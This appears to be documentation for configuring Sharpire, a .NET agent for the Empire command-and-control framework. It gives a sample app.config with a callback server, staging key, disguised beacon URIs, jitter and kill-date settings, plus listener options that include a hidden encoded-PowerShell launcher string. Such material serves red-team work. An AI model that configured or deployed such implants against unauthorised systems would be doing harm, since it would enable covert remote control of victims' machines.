###  Editing app.config

A standard app.config will look similar to this:
```
<?xml version="1.0" encoding="utf-8" ?>
<configuration>
    <configSections>
        <sectionGroup name="applicationSettings" type="System.Configuration.ApplicationSettingsGroup, System, Version=2.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089" >
            <section name="Sharpire.Properties.Settings" type="System.Configuration.ClientSettingsSection, System, Version=2.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089" requirePermission="false" />
        </sectionGroup>
    </configSections>
	<appSettings>
		<!--For multiple control server split them by commas-->
		<add key="ControlServers" value="http://192.168.0.188:80"/>
		<add key="StagingKey" value="zya{68H)&lt;}uY.(Ml|sFNhoSR79Vqj_Wd"/>
		<add key="AgentLanguage" value="dotnet"/>
		<!--Less Common Manditory Settings-->
		<add key="TaskURIs" value="/admin/get.php,/news.php,/login/Mozilla/5.0process.php"/>
		<add key="UserAgent" value="(Windows NT 6.1; WOW64; Trident/7.0; rv:11.0) like Gecko"/>
		<add key="DefaultJitter" value="0.0"/>
		<add key="DefaultDelay" value="5"/>
		<add key="DefaultLostLimit" value="60"/>
		<!--Optional Settings-->
		<add key="StagerUserAgent" value=""/>
		<add key="StagerURI" value=""/>
		<add key="Proxy" value="default"/>
		<add key="ProxyCreds" value=""/>
		<add key="KillDate" value=""/>
		<add key="WorkingHours" value=""/>
	</appSettings>
</configuration>
```

All of these settings can be referenced from the Empire http listener:
```
(Empire: listeners) > info http

http Options:

  Name              Required    Value                            Description
  ----              --------    -------                          -----------
  StagerURI         False                                        URI for the stager. Must use /download/. Example: /download/stager.php
  ProxyCreds        False       default                          Proxy credentials ([domain\]username:password) to use for request (default, none, or other).  KillDate          False                                        Date for the listener to exit (MM/dd/yyyy).
  Name              True        http                             Name for the listener.
  Launcher          True        powershell -noP -sta -w 1 -enc   Launcher string.
  DefaultProfile    True        /admin/get.php,/news.php,/login/ Default communication profile for the agent.
                                process.php|Mozilla/5.0 (Windows
                                NT 6.1; WOW64; Trident/7.0;
                                rv:11.0) like Gecko
  DefaultLostLimit  True        60                               Number of missed checkins before exiting
  Host              True        http://192.168.0.188:80          Hostname/IP for staging.
  Port              True        80                               Port for the listener.
  WorkingHours      False                                        Hours for the agent to operate (09:00-17:00).
  CertPath          False                                        Certificate path for https listeners.
  DefaultJitter     True        0.0                              Jitter in agent reachback interval (0.0-1.0).
  SlackChannel      False       #general                         The Slack channel or DM that notifications will be sent to.
  BindIP            True        0.0.0.0                          The IP to bind to on the control server.
  UserAgent         False       default                          User-agent string to use for the staging request (default, none, or other).
  StagingKey        True        zya{68H)<}uY.(Ml|sFNhoSR79Vqj_Wd Staging key for initial agent negotiation.
  DefaultDelay      True        5                                Agent delay/reach back interval (in seconds).
  SlackToken        False                                        Your SlackBot API token to communicate with your Slack instance.
  ServerVersion     True        Microsoft-IIS/7.5                Server header for the control server.
  Proxy             False       default                          Proxy to use for request (default, none, or other).### 
```

### ControlServers - Mandatory
These are the URLs the agent will call back to contact the listeners. When in doubt use the Host setting from the listener.

### StagingKey - Mandatory
This is the key that will be used to negotiate the session key to encrypt the data in transit. This is done in addition to the SSL/TLS wrapping in HTTPS. This setting is taken from the StagingKey in the listener settings.

### AgentLanguage - Mandatory
This determines if the core agent will be operating using PowerShell or .Net. Valid options are powershell, ps, posh and dotnet, net, clr respectively.

### UserAgent
This the user agent used during web requests. These setting should come from the second half of the pipe (|) delimited DefaultProfile listener setting.

### TaskURIs
These are the pages that are rotated through when calling back to listener. These setting should come from the first half of the pipe (|) delimited DefaultProfile listener setting.

### DefaultDelay
This setting determines the time (in seconds) that the agent waits in between callbacks to the listener. 

### DefaultJitter
This setting determines the random amount time that is add or subtracted to the default delay. Valid values are 0.0 (0% - no jitter) to 1.0 (100% - maximum jitter).

### DefaultLostLimit
If this many call backs to the listener fail the agent will self terminate. Should a successful call back occur, this counter resets. 

### StagerUserAgent
An additional user agent that can be used to during the staging/negotiation phase.

### StagerURI
A custom URI that can be used when staging/negotiating the agent. A listener restriction requires /download/ be in the URI path.

### Proxy
A setting to override the target system's proxy settings. Not yet implemented.

### ProxyCreds
A setting to override the target system's proxy pass-thru credentials. Not yet implemented.

### KillDate
This setting determines the last future date to be active on the target system.

### WorkingHours
This setting causes the agent to only be active during certain hours of the day, e.g. 9:00-5:00